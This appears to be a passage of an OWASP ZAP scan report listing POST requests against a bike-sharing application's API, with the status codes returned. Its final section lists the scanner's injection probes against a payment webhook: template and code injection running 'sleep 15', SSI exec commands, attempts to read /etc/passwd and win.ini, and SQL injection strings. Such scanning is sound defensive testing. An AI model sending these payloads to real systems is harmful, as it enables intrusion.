  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/liberar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/a-almacen
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/a-almacen ()({almacenId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/a-almacen
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/a-almacen ()({almacenId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/a-almacen/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/a-almacen/ ()({almacenId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/aplicar
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/aplicar ()({origenEstacionId,destinoEstacionId,bicicletaIds:[]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/aplicar
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/aplicar ()({origenEstacionId,destinoEstacionId,bicicletaIds:[{}]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/aplicar
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/aplicar ()({origenEstacionId,destinoEstacionId,bicicletaIds:[{}]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/aplicar/
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/aplicar/ ()({origenEstacionId,destinoEstacionId,bicicletaIds:[{}]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes ()({bicicletaId,almacenId,tipo,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes ()({bicicletaId,almacenId,tipo,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/ ()({bicicletaId,almacenId,tipo,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10/cerrar
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10/cerrar ()({resolucion,costo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10/cerrar
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10/cerrar ()({resolucion,costo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10/cerrar/
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10/cerrar/ ()({resolucion,costo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos/reprocesar%3Fid=id
  * Node Name: `http://frontend/api/admin/mensajes-muertos/reprocesar (id)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos/reprocesar/
  * Node Name: `http://frontend/api/admin/mensajes-muertos/reprocesar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/reembolsar
  * Node Name: `http://frontend/api/admin/pagos/10/reembolsar ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/reembolsar
  * Node Name: `http://frontend/api/admin/pagos/10/reembolsar ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/reembolsar/
  * Node Name: `http://frontend/api/admin/pagos/10/reembolsar/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/reintentar
  * Node Name: `http://frontend/api/admin/pagos/10/reintentar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/reintentar/
  * Node Name: `http://frontend/api/admin/pagos/10/reintentar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/reintentar-pendientes
  * Node Name: `http://frontend/api/admin/pagos/reintentar-pendientes`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/reintentar-pendientes/
  * Node Name: `http://frontend/api/admin/pagos/reintentar-pendientes/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10/reprocesar
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10/reprocesar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10/reprocesar/
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10/reprocesar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos/ejecutar
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos/ejecutar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos/ejecutar/
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos/ejecutar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes
  * Node Name: `http://frontend/api/almacenes ()({nombre,direccion,capacidad})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/almacenes
  * Node Name: `http://frontend/api/almacenes ()({nombre,direccion,capacidad})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/
  * Node Name: `http://frontend/api/almacenes/ ()({nombre,direccion,capacidad})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/login
  * Node Name: `http://frontend/api/auth/login ()({email,password})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/auth/login
  * Node Name: `http://frontend/api/auth/login ()({email,password})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://frontend/api/auth/login
  * Node Name: `http://frontend/api/auth/login ()({email,password})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `429`
  * Other Info: ``
* URL: http://frontend/api/auth/login/
  * Node Name: `http://frontend/api/auth/login/ ()({email,password})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/refresh
  * Node Name: `http://frontend/api/auth/refresh ()({refreshToken})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://frontend/api/auth/refresh/
  * Node Name: `http://frontend/api/auth/refresh/ ()({refreshToken})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/register
  * Node Name: `http://frontend/api/auth/register ()({nombre,apellido,email,password,dni,telefono})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/auth/register
  * Node Name: `http://frontend/api/auth/register ()({nombre,apellido,email,password,dni,telefono})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `409`
  * Other Info: ``
* URL: http://frontend/api/auth/register/
  * Node Name: `http://frontend/api/auth/register/ ()({nombre,apellido,email,password,dni,telefono})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas
  * Node Name: `http://frontend/api/bicicletas ()({codigo,almacenId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/bicicletas
  * Node Name: `http://frontend/api/bicicletas ()({codigo,almacenId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/
  * Node Name: `http://frontend/api/bicicletas/ ()({codigo,almacenId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes
  * Node Name: `http://frontend/api/chat/10/mensajes ()({contenido})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes
  * Node Name: `http://frontend/api/chat/10/mensajes ()({contenido})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/
  * Node Name: `http://frontend/api/chat/10/mensajes/ ()({contenido})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones
  * Node Name: `http://frontend/api/estaciones ()({nombre,direccion,latitud,longitud,capacidad})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/estaciones
  * Node Name: `http://frontend/api/estaciones ()({nombre,direccion,latitud,longitud,capacidad})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/estaciones/
  * Node Name: `http://frontend/api/estaciones/ ()({nombre,direccion,latitud,longitud,capacidad})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/anclajes
  * Node Name: `http://frontend/api/estaciones/10/anclajes ()({numero})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/anclajes
  * Node Name: `http://frontend/api/estaciones/10/anclajes ()({numero})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/anclajes/
  * Node Name: `http://frontend/api/estaciones/10/anclajes/ ()({numero})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/geocodificar
  * Node Name: `http://frontend/api/estaciones/10/geocodificar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/geocodificar/
  * Node Name: `http://frontend/api/estaciones/10/geocodificar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/habilitacion
  * Node Name: `http://frontend/api/estaciones/10/habilitacion`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/habilitacion/
  * Node Name: `http://frontend/api/estaciones/10/habilitacion/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias
  * Node Name: `http://frontend/api/membresias ()({nombre,tipo,tiempoPermitidoMinutos,precio,tarifaMinutoExtra,viajesPorDia,tiempoEsperaMinutos,descripcion,promocional,promoHasta})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/membresias
  * Node Name: `http://frontend/api/membresias ()({nombre,tipo,tiempoPermitidoMinutos,precio,tarifaMinutoExtra,viajesPorDia,tiempoEsperaMinutos,descripcion,promocional,promoHasta})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/membresias/
  * Node Name: `http://frontend/api/membresias/ ()({nombre,tipo,tiempoPermitidoMinutos,precio,tarifaMinutoExtra,viajesPorDia,tiempoEsperaMinutos,descripcion,promocional,promoHasta})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/reactivar
  * Node Name: `http://frontend/api/membresias/10/reactivar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/reactivar/
  * Node Name: `http://frontend/api/membresias/10/reactivar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones
  * Node Name: `http://frontend/api/migraciones ()(multipart:archivo)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/migraciones
  * Node Name: `http://frontend/api/migraciones ()(multipart:archivo)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones
  * Node Name: `http://frontend/api/migraciones ()(multipart:archivo)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `413`
  * Other Info: ``
* URL: http://frontend/api/migraciones
  * Node Name: `http://frontend/api/migraciones ()(multipart:rtobject)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones/
  * Node Name: `http://frontend/api/migraciones/ ()(multipart:archivo)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones/validar
  * Node Name: `http://frontend/api/migraciones/validar ()(multipart:archivo)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/migraciones/validar
  * Node Name: `http://frontend/api/migraciones/validar ()(multipart:archivo)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones/validar
  * Node Name: `http://frontend/api/migraciones/validar ()(multipart:archivo)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `413`
  * Other Info: ``
* URL: http://frontend/api/migraciones/validar
  * Node Name: `http://frontend/api/migraciones/validar ()(multipart:rtobject)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones/validar/
  * Node Name: `http://frontend/api/migraciones/validar/ ()(multipart:archivo)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/movimientos-bicis
  * Node Name: `http://frontend/api/movimientos-bicis ()({origenEstacionId,origenAlmacenId,destinoEstacionId,destinoAlmacenId,bicicletaIds:[]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/movimientos-bicis
  * Node Name: `http://frontend/api/movimientos-bicis ()({origenEstacionId,origenAlmacenId,destinoEstacionId,destinoAlmacenId,bicicletaIds:[{}]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/movimientos-bicis
  * Node Name: `http://frontend/api/movimientos-bicis ()({origenEstacionId,origenAlmacenId,destinoEstacionId,destinoAlmacenId,bicicletaIds:[{}]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/movimientos-bicis/
  * Node Name: `http://frontend/api/movimientos-bicis/ ()({origenEstacionId,origenAlmacenId,destinoEstacionId,destinoAlmacenId,bicicletaIds:[{}]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/checkout/
  * Node Name: `http://frontend/api/pagos/10/checkout/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/confirmar
  * Node Name: `http://frontend/api/pagos/10/confirmar ()({referenciaPasarela})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/confirmar
  * Node Name: `http://frontend/api/pagos/10/confirmar ()({referenciaPasarela})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/confirmar/
  * Node Name: `http://frontend/api/pagos/10/confirmar/ ()({referenciaPasarela})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/rechazar
  * Node Name: `http://frontend/api/pagos/10/rechazar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/rechazar/
  * Node Name: `http://frontend/api/pagos/10/rechazar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/sincronizar
  * Node Name: `http://frontend/api/pagos/10/sincronizar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/sincronizar/
  * Node Name: `http://frontend/api/pagos/10/sincronizar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("5642274606095224535.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("5;URL='https://5642274606095224535.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("5;URL='https://5642274606095224535.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
